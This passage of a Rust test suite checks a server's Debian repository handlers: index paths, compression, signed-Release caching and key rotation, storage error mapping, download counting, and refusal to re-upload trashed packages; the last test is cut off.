        for (dist, suffix, expected) in &cases {
            let path = format!("dists/{}/{}", dist, suffix);
            assert_eq!(
                &path, expected,
                "path mismatch for dist={}, suffix={}",
                dist, suffix
            );
        }
    }

    #[test]
    fn test_upstream_url_assembly_matches_debian_org() {
        // Full URL assembly: upstream_url + "/" + dists path must point at
        // the real Debian mirror.
        let upstream = "http://deb.debian.org/debian";
        let path = format!("dists/{}/{}", "trixie", "InRelease");
        let full_url = format!("{}/{}", upstream.trim_end_matches('/'), path);
        assert_eq!(
            full_url,
            "http://deb.debian.org/debian/dists/trixie/InRelease"
        );
    }

    // -----------------------------------------------------------------------
    // XZ compression round-trip
    // -----------------------------------------------------------------------

    #[test]
    fn test_xz_compress_round_trip() {
        let original = b"Package: hello\nVersion: 1.0\nArchitecture: amd64\n";
        let compressed = xz_compress(original).expect("xz compression should succeed");
        // XZ magic bytes: 0xFD, '7', 'z', 'X', 'Z', 0x00
        assert_eq!(&compressed[..6], &[0xFD, b'7', b'z', b'X', b'Z', 0x00]);
        // Decompress and verify round-trip
        use std::io::Read;
        let mut decoder = xz2::read::XzDecoder::new(&compressed[..]);
        let mut decompressed = Vec::new();
        decoder
            .read_to_end(&mut decompressed)
            .expect("xz decompression should succeed");
        assert_eq!(decompressed, original);
    }

    #[test]
    fn test_xz_compress_empty_input() {
        let compressed = xz_compress(b"").expect("xz compression of empty input should succeed");
        assert!(!compressed.is_empty(), "xz output is never zero-length");
        use std::io::Read;
        let mut decoder = xz2::read::XzDecoder::new(&compressed[..]);
        let mut decompressed = Vec::new();
        decoder.read_to_end(&mut decompressed).unwrap();
        assert!(decompressed.is_empty());
    }

    // -----------------------------------------------------------------------
    // content_type_for_dists_path
    // -----------------------------------------------------------------------

    #[test]
    fn test_content_type_for_dists_path_xz() {
        assert_eq!(
            content_type_for_dists_path("main/i18n/Translation-en.xz"),
            "application/x-xz"
        );
        assert_eq!(
            content_type_for_dists_path("main/binary-amd64/Packages.xz"),
            "application/x-xz"
        );
    }

    #[test]
    fn test_content_type_for_dists_path_gz() {
        assert_eq!(
            content_type_for_dists_path("main/i18n/Translation-en.gz"),
            "application/gzip"
        );
    }

    #[test]
    fn test_content_type_for_dists_path_bz2() {
        assert_eq!(
            content_type_for_dists_path("main/source/Sources.bz2"),
            "application/x-bzip2"
        );
    }

    #[test]
    fn test_content_type_for_dists_path_plain() {
        assert_eq!(
            content_type_for_dists_path("main/i18n/Translation-en"),
            "text/plain; charset=utf-8"
        );
        assert_eq!(
            content_type_for_dists_path("main/source/Sources"),
            "text/plain; charset=utf-8"
        );
    }

    #[test]
    fn test_content_type_for_dists_path_zstd() {
        assert_eq!(
            content_type_for_dists_path("main/binary-amd64/Packages.zst"),
            "application/zstd"
        );
    }

    #[test]
    fn test_content_type_for_dists_path_lz4() {
        assert_eq!(
            content_type_for_dists_path("main/binary-amd64/Packages.lz4"),
            "application/x-lz4"
        );
    }

    #[test]
    fn test_content_type_for_dists_path_zstd_long_extension() {
        assert_eq!(
            content_type_for_dists_path("main/binary-arm64/Packages.zstd"),
            "application/zstd"
        );
    }

    // -----------------------------------------------------------------------
    // strip_binary_arch_prefix
    // -----------------------------------------------------------------------

    #[test]
    fn test_strip_binary_arch_prefix_amd64() {
        assert_eq!(strip_binary_arch_prefix("binary-amd64"), "amd64");
    }

    #[test]
    fn test_strip_binary_arch_prefix_arm64() {
        assert_eq!(strip_binary_arch_prefix("binary-arm64"), "arm64");
    }

    #[test]
    fn test_strip_binary_arch_prefix_i386() {
        assert_eq!(strip_binary_arch_prefix("binary-i386"), "i386");
    }

    #[test]
    fn test_strip_binary_arch_prefix_all() {
        assert_eq!(strip_binary_arch_prefix("binary-all"), "all");
    }

    #[test]
    fn test_strip_binary_arch_prefix_no_prefix() {
        assert_eq!(strip_binary_arch_prefix("amd64"), "amd64");
    }

    #[test]
    fn test_strip_binary_arch_prefix_empty() {
        assert_eq!(strip_binary_arch_prefix(""), "");
    }

    // -----------------------------------------------------------------------
    // packages_index_suffix
    // -----------------------------------------------------------------------

    #[test]
    fn test_packages_index_suffix_uncompressed() {
        assert_eq!(
            packages_index_suffix("main", "binary-amd64", ""),
            "main/binary-amd64/Packages"
        );
    }

    #[test]
    fn test_packages_index_suffix_gz() {
        assert_eq!(
            packages_index_suffix("main", "binary-amd64", "gz"),
            "main/binary-amd64/Packages.gz"
        );
    }

    #[test]
    fn test_packages_index_suffix_xz() {
        assert_eq!(
            packages_index_suffix("main", "binary-amd64", "xz"),
            "main/binary-amd64/Packages.xz"
        );
    }

    #[test]
    fn test_packages_index_suffix_non_free_arm64() {
        assert_eq!(
            packages_index_suffix("non-free", "binary-arm64", "xz"),
            "non-free/binary-arm64/Packages.xz"
        );
    }

    #[test]
    fn test_packages_index_suffix_contrib() {
        assert_eq!(
            packages_index_suffix("contrib", "binary-i386", "gz"),
            "contrib/binary-i386/Packages.gz"
        );
    }

    // -----------------------------------------------------------------------
    // build_packages_xz (integration of build_packages_text + xz_compress)
    // -----------------------------------------------------------------------

    #[test]
    fn test_build_packages_xz_single_entry() {
        let entries = vec![package_entry(
            "curl",
            "7.88.1-10",
            "amd64",
            "pool/main/c/curl/curl_7.88.1-10_amd64.deb",
            311296,
            "abcdef1234567890",
            "command line tool for transferring data with URL syntax",
        )];
        let compressed = build_packages_xz(&entries).expect("xz compression should succeed");
        // Verify XZ magic bytes
        assert_eq!(&compressed[..6], &[0xFD, b'7', b'z', b'X', b'Z', 0x00]);
        // Decompress and verify it contains the expected package text
        use std::io::Read;
        let mut decoder = xz2::read::XzDecoder::new(&compressed[..]);
        let mut decompressed = String::new();
        decoder.read_to_string(&mut decompressed).unwrap();
        assert!(decompressed.contains("Package: curl\n"));
        assert!(decompressed.contains("Version: 7.88.1-10\n"));
        assert!(decompressed.contains("Architecture: amd64\n"));
    }

    #[test]
    fn test_build_packages_xz_multiple_entries() {
        let entries = vec![
            package_entry(
                "nginx",
                "1.24.0",
                "amd64",
                "pool/main/n/nginx/nginx_1.24.0_amd64.deb",
                1024,
                "aaa",
                "HTTP server",
            ),
            package_entry(
                "curl",
                "8.0.0",
                "amd64",
                "pool/main/c/curl/curl_8.0.0_amd64.deb",
                2048,
                "bbb",
                "URL transfer tool",
            ),
        ];
        let compressed = build_packages_xz(&entries).expect("xz compression should succeed");
        use std::io::Read;
        let mut decoder = xz2::read::XzDecoder::new(&compressed[..]);
        let mut decompressed = String::new();
        decoder.read_to_string(&mut decompressed).unwrap();
        assert!(decompressed.contains("Package: nginx\n"));
        assert!(decompressed.contains("Package: curl\n"));
        // Entries separated by blank line
        assert!(decompressed.contains("\n\n"));
    }

    #[test]
    fn test_build_packages_xz_empty_entries() {
        let entries: Vec<PackageEntry> = vec![];
        let compressed = build_packages_xz(&entries).expect("xz of empty input should succeed");
        use std::io::Read;
        let mut decoder = xz2::read::XzDecoder::new(&compressed[..]);
        let mut decompressed = String::new();
        decoder.read_to_string(&mut decompressed).unwrap();
        assert!(decompressed.is_empty());
    }

    // -----------------------------------------------------------------------
    // xz_compress with realistic Packages-sized data
    // -----------------------------------------------------------------------

    #[test]
    fn test_xz_compress_large_packages_text() {
        // Generate a realistic multi-package index (the kind of data the
        // handler compresses in production).
        let mut text = String::new();
        for i in 0..50 {
            if i > 0 {
                text.push('\n');
            }
            text.push_str(&format!("Package: libfoo{}\n", i));
            text.push_str(&format!("Version: 1.0.{}\n", i));
            text.push_str("Architecture: amd64\n");
            text.push_str(&format!(
                "Filename: pool/main/libf/libfoo{}/libfoo{}_1.0.{}_amd64.deb\n",
                i, i, i
            ));
            text.push_str("Size: 10240\n");
            text.push_str("SHA256: deadbeef\n");
            text.push_str("Description: Test library\n");
        }
        let compressed = xz_compress(text.as_bytes()).expect("xz compression should succeed");
        // XZ compresses well on repetitive data
        assert!(
            compressed.len() < text.len(),
            "compressed ({}) should be smaller than original ({})",
            compressed.len(),
            text.len()
        );
        use std::io::Read;
        let mut decoder = xz2::read::XzDecoder::new(&compressed[..]);
        let mut decompressed = Vec::new();
        decoder.read_to_end(&mut decompressed).unwrap();
        assert_eq!(decompressed, text.as_bytes());
    }

    // -----------------------------------------------------------------------
    // Pure helpers added alongside the OpenPGP signing flow (#1236). These
    // are the path-shape parsers and string builders that the Debian
    // handlers exercise before they touch the DB or storage; locking them
    // down keeps the per-PR coverage gate above the 70% floor and pins
    // exact behavior so a future refactor of the dists/* route shape (or
    // the `binary-{arch}` segment convention) shows up as a test break.
    // -----------------------------------------------------------------------

    #[test]
    fn test_parse_deb_filename_standard() {
        let info = parse_deb_filename("hello_2.10-2_amd64.deb").expect("standard shape parses");
        assert_eq!(info.name, "hello");
        assert_eq!(info.version, "2.10-2");
        assert_eq!(info.arch, "amd64");
    }

    #[test]
    fn test_parse_deb_filename_missing_deb_suffix() {
        // No .deb suffix at all -- strip_suffix returns None.
        assert!(parse_deb_filename("hello_2.10-2_amd64").is_none());
    }

    #[test]
    fn test_parse_deb_filename_only_two_segments() {
        // Two underscores would be required; this has one.
        assert!(parse_deb_filename("hello_amd64.deb").is_none());
    }

    #[test]
    fn test_parse_deb_filename_version_may_contain_underscores() {
        // splitn(3) caps at three pieces, so any extra underscores in
        // segment 3 become part of the `arch` field. This pins the
        // splitn behaviour so a future refactor that bumps the split
        // depth shows up as an explicit test break.
        let info = parse_deb_filename("pkg_1.0_amd64_extra.deb").expect("splitn yields 3 segments");
        assert_eq!(info.name, "pkg");
        assert_eq!(info.version, "1.0");
        assert_eq!(info.arch, "amd64_extra");
    }

    #[test]
    fn test_strip_binary_arch_prefix_present() {
        assert_eq!(strip_binary_arch_prefix("binary-amd64"), "amd64");
    }

    #[test]
    fn test_strip_binary_arch_prefix_absent() {
        // Without the binary- prefix the input is returned unchanged.
        assert_eq!(strip_binary_arch_prefix("amd64"), "amd64");
    }

    #[test]
    fn test_strip_binary_arch_prefix_only_prefix() {
        // Edge case: the prefix is the entire input.
        assert_eq!(strip_binary_arch_prefix("binary-"), "");
    }

    #[test]
    fn test_packages_index_suffix_plain() {
        assert_eq!(
            packages_index_suffix("main", "binary-amd64", ""),
            "main/binary-amd64/Packages"
        );
    }

    #[test]
    fn test_packages_index_suffix_compressed() {
        assert_eq!(
            packages_index_suffix("main", "binary-amd64", "gz"),
            "main/binary-amd64/Packages.gz"
        );
        assert_eq!(
            packages_index_suffix("contrib", "binary-arm64", "xz"),
            "contrib/binary-arm64/Packages.xz"
        );
    }

    #[test]
    fn test_parse_packages_request_wrong_segment_count() {
        // Two segments -- caller should fall through to the upstream
        // proxy, not handle it as a Packages request.
        assert!(parse_packages_request("main/Packages").is_none());
        // Four segments.
        assert!(parse_packages_request("main/binary-amd64/extra/Packages").is_none());
    }

    #[test]
    fn test_parse_packages_request_missing_binary_prefix() {
        // Middle segment must start with "binary-"; "src-" is a real
        // Debian segment but is not handled here.
        assert!(parse_packages_request("main/src-amd64/Sources").is_none());
        assert!(parse_packages_request("main/amd64/Packages").is_none());
    }

    #[test]
    fn test_parse_packages_request_unknown_extension() {
        // Anything other than Packages / Packages.gz / Packages.xz
        // is None so the caller proxies to upstream.
        assert!(parse_packages_request("main/binary-amd64/Packages.bz2").is_none());
        assert!(parse_packages_request("main/binary-amd64/Release").is_none());
    }

    // ---------------------------------------------------------------------
    // signed_release_cache_key (#1236)
    //
    // The cache key must be stable for a given (variant, content, key
    // fingerprint) triple and must differ for InRelease vs Release.gpg
    // and across key rotations, so a key rotation cannot accidentally
    // serve a stale signature from a previous fingerprint.
    // ---------------------------------------------------------------------

    #[test]
    fn test_signed_release_cache_key_is_deterministic() {
        let a = signed_release_cache_key(SignedReleaseVariant::InRelease, "Release\n", "abcd");
        let b = signed_release_cache_key(SignedReleaseVariant::InRelease, "Release\n", "abcd");
        assert_eq!(a, b);
        // SHA-256 hex = 64 chars.
        assert_eq!(a.len(), 64);
    }

    #[test]
    fn test_signed_release_cache_key_variant_namespaces_collide_safely() {
        let a = signed_release_cache_key(SignedReleaseVariant::InRelease, "Release\n", "abcd");
        let b = signed_release_cache_key(SignedReleaseVariant::ReleaseGpg, "Release\n", "abcd");
        assert_ne!(a, b);
    }

    #[test]
    fn test_signed_release_cache_key_content_change_rotates_key() {
        let a = signed_release_cache_key(SignedReleaseVariant::InRelease, "Release\n", "abcd");
        let b =
            signed_release_cache_key(SignedReleaseVariant::InRelease, "Release-changed\n", "abcd");
        assert_ne!(a, b);
    }

    #[test]
    fn test_signed_release_cache_key_fingerprint_change_rotates_key() {
        // A signing-key rotation must rotate the cache key so we never
        // serve a signature produced by a deactivated key.
        let a = signed_release_cache_key(SignedReleaseVariant::InRelease, "Release\n", "abcd");
        let b = signed_release_cache_key(SignedReleaseVariant::InRelease, "Release\n", "ef01");
        assert_ne!(a, b);
    }

    // ---------------------------------------------------------------------
    // signed-Release cache expiry (#1327)
    //
    // The cache is keyed by content hash, so a distribution whose Release
    // never changes would keep serving one signature indefinitely — straight
    // past the expiration subpacket that signature now carries. These tests
    // pin the age bound. `build_state` needs no live database for these
    // functions (they only touch `state.config` and the in-process maps), so
    // a lazy pool keeps them running everywhere.
    // ---------------------------------------------------------------------

    /// Build a state whose signature expiry is `expiry_seconds`.
    fn cache_test_state(expiry_seconds: u64) -> (SharedState, tempfile::TempDir) {
        let dir = tempfile::tempdir().expect("tempdir");
        let pool = sqlx::PgPool::connect_lazy("postgres://fake:fake@127.0.0.1:1/fake")
            .expect("connect_lazy");
        let state = crate::api::handlers::test_db_helpers::build_state_with(
            pool,
            dir.path().to_str().expect("utf-8 temp path"),
            |cfg| cfg.signature_expiry_seconds = expiry_seconds,
        );
        (state, dir)
    }

    /// Overwrite an entry's `inserted_at` to simulate the passage of time
    /// without sleeping.
    async fn backdate(state: &SharedState, cache_key: &str, age: chrono::Duration) {
        let mut cache = state.signed_release_cache.write().await;
        let entry = cache.get_mut(cache_key).expect("entry present");
        entry.inserted_at = chrono::Utc::now() - age;
    }

    #[tokio::test]
    async fn signed_release_cache_serves_a_fresh_entry() {
        let (state, _dir) = cache_test_state(604_800);
        signed_release_cache_put(
            &state,
            "repo",
            "bookworm",
            "k1".to_string(),
            Bytes::from_static(b"signed"),
        )
        .await;
        assert_eq!(
            signed_release_cache_get(&state, "k1").await,
            Some(Bytes::from_static(b"signed")),
            "an entry just inserted must be served"
        );
    }

    #[tokio::test]
    async fn signed_release_cache_evicts_an_entry_past_the_signature_window() {
        let (state, _dir) = cache_test_state(604_800);
        signed_release_cache_put(
            &state,
            "repo",
            "bookworm",
            "k1".to_string(),
            Bytes::from_static(b"signed"),
        )
        .await;

        // Six days: inside 7d - 1h, still served.
        backdate(&state, "k1", chrono::Duration::days(6)).await;
        assert!(
            signed_release_cache_get(&state, "k1").await.is_some(),
            "an entry inside the window must still be served"
        );

        // Seven days: past 7d - 1h. Must miss AND be dropped, so the caller
        // re-signs rather than serving a signature at or past its expiry.
        backdate(&state, "k1", chrono::Duration::days(7)).await;
        assert!(
            signed_release_cache_get(&state, "k1").await.is_none(),
            "an entry past the signature window must not be served"
        );
        assert!(
            !state.signed_release_cache.read().await.contains_key("k1"),
            "a stale entry must be evicted, not left to accumulate"
        );
    }

    #[tokio::test]
    async fn signed_release_cache_has_no_age_bound_when_expiry_is_disabled() {
        let (state, _dir) = cache_test_state(0);
        signed_release_cache_put(
            &state,
            "repo",
            "bookworm",
            "k1".to_string(),
            Bytes::from_static(b"signed"),
        )
        .await;
        backdate(&state, "k1", chrono::Duration::days(3650)).await;
        assert!(
            signed_release_cache_get(&state, "k1").await.is_some(),
            "with SIGNATURE_EXPIRY_SECONDS=0 only content-keyed invalidation \
             applies, exactly as before #1327"
        );
    }

    #[tokio::test]
    async fn signed_release_cache_miss_on_unknown_key_is_not_an_eviction() {
        let (state, _dir) = cache_test_state(604_800);
        assert!(signed_release_cache_get(&state, "absent").await.is_none());
    }

    /// #5685: `pool_download`'s `get_stream` answered a hard-coded 500 on any
    /// storage failure. A store that is down now answers `503` with
    /// `Retry-After`, one that is full `507` without it, and neither body
    /// carries the backend's text.
    #[tokio::test]
    async fn pool_download_maps_storage_outage_and_full_without_echoing_the_error_5685() {
        use crate::api::handlers::test_db_helpers as tdh;

        let Some(fx) = tdh::Fixture::setup("local", "debian").await else {
            return;
        };
        let path = "pool/main/o/outage5685/outage5685_1.0_amd64.deb";
        let repo = fx.repo_info("local", None);
        tdh::seed_artifact(
            &fx.state,
            &fx.pool,
            &repo,
            path,
            path,
            "outage5685",
            "1.0",
            DEBIAN_BINARY_CONTENT_TYPE,
            Bytes::from_static(b"!<arch>\n5685"),
            fx.user_id,
        )
        .await;

        for (message, want, want_body) in [
            (
                tdh::minio_unreachable_error(),
                StatusCode::SERVICE_UNAVAILABLE,
                crate::error::STORAGE_UNAVAILABLE_MESSAGE,
            ),
            (
                tdh::minio_quota_exceeded_error(),
                StatusCode::INSUFFICIENT_STORAGE,
                crate::error::STORAGE_FULL_MESSAGE,
            ),
        ] {
            let state =
                tdh::route_repo_to_failing_storage(&fx.pool, &fx.state, fx.repo_id, &message).await;
            let app = tdh::router_with_auth(
                super::router(),
                state,
                tdh::make_auth(fx.user_id, &fx.username),
            );
            let (status, body, headers) =
                tdh::send_with_headers(app, tdh::get(format!("/{}/{path}", fx.repo_key))).await;
            assert_eq!(status, want, "GET: {}", String::from_utf8_lossy(&body));
            assert_eq!(
                headers.contains_key(axum::http::header::RETRY_AFTER),
                want == StatusCode::SERVICE_UNAVAILABLE,
                "Retry-After only on the 503"
            );
            assert_eq!(&body[..], want_body.as_bytes());
            tdh::assert_no_storage_backend_text("debian pool download", &body);
        }
        fx.teardown().await;
    }
}

#[cfg(test)]
pub(crate) fn append_ar_member(out: &mut Vec<u8>, name: &str, content: &[u8]) {
    let header = format!(
        "{:<16}{:<12}{:<6}{:<6}{:<8}{:<10}`\n",
        name,
        0,
        0,
        0,
        "100644",
        content.len()
    );
    assert_eq!(header.len(), 60, "ar header must be exactly 60 bytes");
    out.extend_from_slice(header.as_bytes());
    out.extend_from_slice(content);
    if content.len() % 2 == 1 {
        out.push(b'\n');
    }
}

#[cfg(test)]
pub(crate) fn control_tar_gz(control: &str) -> Vec<u8> {
    let mut builder = tar::Builder::new(Vec::new());
    let mut header = tar::Header::new_gnu();
    header.set_size(control.len() as u64);
    header.set_mode(0o644);
    header.set_cksum();
    builder
        .append_data(&mut header, "./control", control.as_bytes())
        .expect("append control file");
    builder.finish().expect("finish control.tar");
    let tar_bytes = builder.into_inner().expect("control.tar bytes");
    gzip_compress(&tar_bytes).expect("gzip control.tar")
}

#[cfg(test)]
fn empty_data_tar_gz() -> Vec<u8> {
    let mut builder = tar::Builder::new(Vec::new());
    builder.finish().expect("finish data.tar");
    let tar_bytes = builder.into_inner().expect("data.tar bytes");
    gzip_compress(&tar_bytes).expect("gzip data.tar")
}

#[cfg(test)]
pub(crate) fn minimal_deb(
    package: &str,
    version: &str,
    architecture: &str,
    description: &str,
) -> Vec<u8> {
    let control = format!(
        "Package: {package}\n\
         Version: {version}\n\
         Architecture: {architecture}\n\
         Maintainer: Test Maintainer <test@example.local>\n\
         Installed-Size: 7\n\
         Depends: libc6 (>= 2.36)\n\
         Section: utils\n\
         Priority: optional\n\
         Homepage: https://example.local/{package}\n\
         Description: {description}\n\
         {description_continuation}",
        description_continuation = " extended description line\n",
    );

    let mut deb = Vec::new();
    deb.extend_from_slice(b"!<arch>\n");
    append_ar_member(&mut deb, "debian-binary", b"2.0\n");
    append_ar_member(&mut deb, "control.tar.gz", &control_tar_gz(&control));
    append_ar_member(&mut deb, "data.tar.gz", &empty_data_tar_gz());
    deb
}

#[cfg(ak_test_shard = "handlers-1")]
#[cfg(test)]
mod upload_db_tests {
    use super::*;
    use crate::api::handlers::test_db_helpers as tdh;

    fn headers_with_replication(value: &str) -> HeaderMap {
        let mut headers = HeaderMap::new();
        headers.insert(
            "x-artifact-keeper-replication",
            axum::http::HeaderValue::from_str(value).unwrap(),
        );
        headers
    }

    #[test]
    fn test_should_enqueue_debian_sync_tasks_for_direct_upload() {
        assert!(should_enqueue_debian_sync_tasks(&HeaderMap::new()));
    }

    #[test]
    fn test_should_enqueue_debian_sync_tasks_skips_peer_replication() {
        assert!(!should_enqueue_debian_sync_tasks(
            &headers_with_replication("true")
        ));
    }

    /// #3446: a PROXIED `.deb` must increment the Downloads counter.
    ///
    /// The Remote pool arm streamed the upstream body straight back and never
    /// recorded, so an apt-facing Debian proxy reported 0 downloads forever no
    /// matter how much traffic it carried. Asserted through
    /// `download_counts_by_paths`, the same lookup the artifact listing uses
    /// (#3388), across a cold miss and a warm cache hit.
    #[tokio::test]
    async fn proxied_deb_download_is_counted_3446() {
        use wiremock::matchers::{method as wm_method, path as wm_path};
        use wiremock::{Mock, MockServer, ResponseTemplate};

        let Some(fx) = tdh::Fixture::setup("remote", "debian").await else {
            return;
        };

        let deb_path = "main/c/counted/counted_1.0-1_amd64.deb";
        let body = b"not a real .deb, but real bytes".repeat(6);

        let server = MockServer::start().await;
        Mock::given(wm_method("GET"))
            .and(wm_path(format!("/pool/{deb_path}")))
            .respond_with(ResponseTemplate::new(200).set_body_bytes(body.clone()))
            .mount(&server)
            .await;

        let (state, _cache) = tdh::rewire_remote_proxy(&fx, &server.uri()).await;

        // The proxy-cache key the pool arm commits under, which is also the
        // `proxy_cache_artifacts.path` the listing renders.
        let cache_path = format!("pool/{deb_path}");
        let counted = |path: String| {
            let pool = fx.pool.clone();
            let repo_id = fx.repo_id;
            async move {
                crate::services::proxy_catalog::download_counts_by_paths(
                    &pool,
                    repo_id,
                    std::slice::from_ref(&path),
                )
                .await
                .expect("count proxy downloads")
                .get(&path)
                .copied()
                .unwrap_or(0)
            }
        };

        assert_eq!(
            counted(cache_path.clone()).await,
            0,
            "negative control: nothing counted before the first download"
        );

        for expected in 1..=2i64 {
            let (status, served) = tdh::send(
                tdh::router_anon(super::router(), state.clone()),
                tdh::get(format!("/{}/pool/{}", fx.repo_key, deb_path)),
            )
            .await;
            assert_eq!(status, StatusCode::OK, "proxied .deb must be served");
            assert_eq!(&served[..], &body[..], "the full .deb body is served");
            assert_eq!(
                counted(cache_path.clone()).await,
                expected,
                "#3446: proxied .deb download {expected} must be counted (cold miss \
                 then warm cache hit); a 0 here is the original bug"
            );
        }
    }

    /// GHSA-2f3m-rx6c-qp6f: a trashed package is not uploaded again with
    /// other bytes. The pre-insert purge used to drop the tombstone before the
    /// service's release-immutability check could read it.
    #[tokio::test]
    async fn upload_of_trashed_package_with_different_bytes_is_refused() {
        let Some(f) = tdh::Fixture::setup("local", "debian").await else {
            return;
        };
        let original = minimal_deb("ak-trashed", "1.0-1", "amd64", "original");
        let swapped = minimal_deb("ak-trashed", "1.0-1", "amd64", "swapped!");
        let uri = format!(
            "/{}/pool/main/a/ak-trashed/ak-trashed_1.0-1_amd64.deb",
            f.repo_key
        );
        let outcome = tdh::republish_over_trashed_release(
            &f,
            super::router,
            &|body| tdh::put(uri.clone(), Bytes::copy_from_slice(body)),
            &original,
            &swapped,
        )
        .await;
        f.teardown().await;
        outcome.assert_refused_untouched();
    }

    #[tokio::test]
    async fn pool_upload_populates_debian_metadata_packages_and_indexes() {
        let Some(f) = tdh::Fixture::setup("local", "debian").await else {
            return;
        };

        let package = "ak-debian-indexed";
        let version = "1.2.3-1";
        let arch = "amd64";
        let deb = minimal_deb(package, version, arch, "indexed Debian package");
        let app = f.router_with_auth(super::router());
        let path = format!("a/{package}/{package}_{version}_{arch}.deb");
        let uri = format!("/{}/pool/main/{}", f.repo_key, path);
        let (status, body) = tdh::send(app.clone(), tdh::put(uri, Bytes::from(deb))).await;
        assert_eq!(
            status,
            StatusCode::CREATED,
            "upload failed: {}",
            String::from_utf8_lossy(&body)
        );

        let artifact: (uuid::Uuid, String, String, Option<String>, String) = sqlx::query_as(
            "SELECT id, path, name, version, checksum_sha256 FROM artifacts \
             WHERE repository_id = $1 AND name = $2 AND is_deleted = false",
        )
        .bind(f.repo_id)
        .bind(package)
        .fetch_one(&f.pool)
        .await
        .expect("query uploaded artifact");
        assert_eq!(
            artifact.1,
            format!("pool/main/a/{package}/{package}_{version}_{arch}.deb")
        );
        assert_eq!(artifact.2, package);
        assert_eq!(artifact.3.as_deref(), Some(version));
        assert_eq!(artifact.4.len(), 64);

        let metadata: (serde_json::Value,) =
            sqlx::query_as("SELECT metadata FROM artifact_metadata WHERE artifact_id = $1")
                .bind(artifact.0)
                .fetch_one(&f.pool)
                .await
                .expect("query Debian artifact metadata");
        assert_eq!(metadata.0["format"], "debian");
        assert_eq!(metadata.0["component"], "main");
        assert_eq!(metadata.0["architecture"], arch);
        assert_eq!(metadata.0["control"]["package"], package);
        assert_eq!(metadata.0["control"]["version"], version);
        assert_eq!(metadata.0["control"]["depends"][0], "libc6 (>= 2.36)");

        let pkg: (String, Option<String>, Option<serde_json::Value>) = sqlx::query_as(
            "SELECT version, description, metadata FROM packages \
             WHERE repository_id = $1 AND name = $2",
        )
        .bind(f.repo_id)
        .bind(package)
        .fetch_one(&f.pool)
        .await
        .expect("query package catalog");
        assert_eq!(pkg.0, version);
        assert_eq!(
            pkg.1.as_deref(),
            Some("indexed Debian package\nextended description line")
        );
        let pkg_meta = pkg.2.expect("package metadata should be set");
        assert_eq!(pkg_meta["format"], "debian");
        assert_eq!(pkg_meta["architecture"], arch);
        assert_eq!(pkg_meta["component"], "main");

        let version_rows: (i64,) = sqlx::query_as(
            "SELECT COUNT(*)::bigint FROM package_versions pv \
             JOIN packages p ON p.id = pv.package_id \
             WHERE p.repository_id = $1 AND p.name = $2 AND pv.version = $3",
        )
        .bind(f.repo_id)
        .bind(package)
        .bind(version)
        .fetch_one(&f.pool)
        .await
        .expect("query package_versions");
        assert_eq!(version_rows.0, 1);

        let (status, packages_body) = tdh::send(
            app.clone(),
            tdh::get(format!(
                "/{}/dists/bookworm/main/binary-amd64/Packages",
                f.repo_key
            )),
        )
        .await;
        assert_eq!(status, StatusCode::OK);
        let packages_text = String::from_utf8(packages_body.to_vec()).unwrap();
        assert!(packages_text.contains(&format!("Package: {package}\n")));
        assert!(packages_text.contains("Architecture: amd64\n"));
        assert!(packages_text.contains("Depends: libc6 (>= 2.36)\n"));
        assert!(packages_text
            .contains("Description: indexed Debian package\n extended description line\n"));
        assert!(packages_text.contains("SHA256: "));

        let (status, all_body) = tdh::send(
            app.clone(),
            tdh::get(format!(
                "/{}/dists/bookworm/main/binary-all/Packages",
                f.repo_key
            )),
        )
        .await;
        assert_eq!(status, StatusCode::OK);
        let all_text = String::from_utf8(all_body.to_vec()).unwrap();
        assert!(
            !all_text.contains(&format!("Package: {package}\n")),
            "binary-all must not contain arch-specific packages"
        );

        let (status, release_body) = tdh::send(
            app,
            tdh::get(format!("/{}/dists/bookworm/Release", f.repo_key)),
        )
        .await;
        assert_eq!(status, StatusCode::OK);
        let release = String::from_utf8(release_body.to_vec()).unwrap();
        assert!(release.contains("Architectures: amd64\n"));
        assert!(release.contains("Components: main\n"));
        assert!(release.contains("MD5Sum:\n"));
        assert!(release.contains("SHA1:\n"));
        assert!(release.contains("SHA256:\n"));
        assert!(release.contains("main/binary-amd64/Packages\n"));
        assert!(release.contains("main/binary-amd64/Packages.gz\n"));
        assert!(release.contains("main/binary-amd64/Packages.xz\n"));

        f.teardown().await;
    }

    /// #1329 end to end through the handlers: after a rotation, InRelease and
    /// Release.gpg carry a signature from each key (the pre-rotation cache
    /// entry is not reused) and gpg-key.asc serves both keys.
    #[tokio::test]
    async fn rotation_dual_signs_inrelease_and_serves_both_keys_1329() {
        use pgp::composed::cleartext::CleartextSignedMessage;
        use pgp::composed::{Deserializable, SignedPublicKey, StandaloneSignature};

        let Some(f) = tdh::Fixture::setup("local", "debian").await else {
            return;
        };
        let svc = SigningService::new(f.pool.clone(), &f.state.config.jwt_secret);
        let key = svc
            .create_key(crate::services::signing_service::CreateKeyRequest {
                repository_id: Some(f.repo_id),
                name: format!("deb-sign-{}", f.repo_key),
                key_type: "gpg".to_string(),
                algorithm: crate::services::signing_service::ED25519_ALGORITHM.to_string(),
                uid_name: None,
                uid_email: None,
                created_by: None,
            })
            .await
            .expect("create signing key");
        svc.update_signing_config(f.repo_id, Some(key.id), true, false, false)
            .await
            .expect("attach signing key");

        let app = f.router_with_auth(super::router());
        let deb = minimal_deb("ak-rotate", "1.0-1", "amd64", "rotation test");
        let uri = format!(
            "/{}/pool/main/a/ak-rotate/ak-rotate_1.0-1_amd64.deb",
            f.repo_key
        );
        let (status, _) = tdh::send(app.clone(), tdh::put(uri, Bytes::from(deb))).await;
        assert_eq!(status, StatusCode::CREATED);

        let fetch = |path: &'static str| {
            let app = app.clone();
            let uri = format!("/{}/{}", f.repo_key, path);
            async move {
                let (status, body) = tdh::send(app, tdh::get(uri)).await;
                assert_eq!(
                    status,
                    StatusCode::OK,
                    "{path}: {}",
                    String::from_utf8_lossy(&body)
                );
                String::from_utf8(body.to_vec()).unwrap()
            }
        };
        let inrelease_sigs = |text: &str| {
            CleartextSignedMessage::from_string(text)
                .unwrap()
                .0
                .signatures()
                .len()
        };
        let detached_sigs = |text: &str| {
            StandaloneSignature::from_string_many(text)
                .unwrap()
                .0
                .count()
        };
        let keys = |text: &str| SignedPublicKey::from_string_many(text).unwrap().0.count();

        // Warm the signed-Release cache with the single-key signature.
        assert_eq!(inrelease_sigs(&fetch("dists/bookworm/InRelease").await), 1);
        assert_eq!(detached_sigs(&fetch("dists/bookworm/Release.gpg").await), 1);
        assert_eq!(keys(&fetch("gpg-key.asc").await), 1);

        let new = svc.rotate_key(key.id, None).await.expect("rotate");

        let inrelease = fetch("dists/bookworm/InRelease").await;
        assert_eq!(
            inrelease_sigs(&inrelease),
            2,
            "old + new signature after rotation"
        );
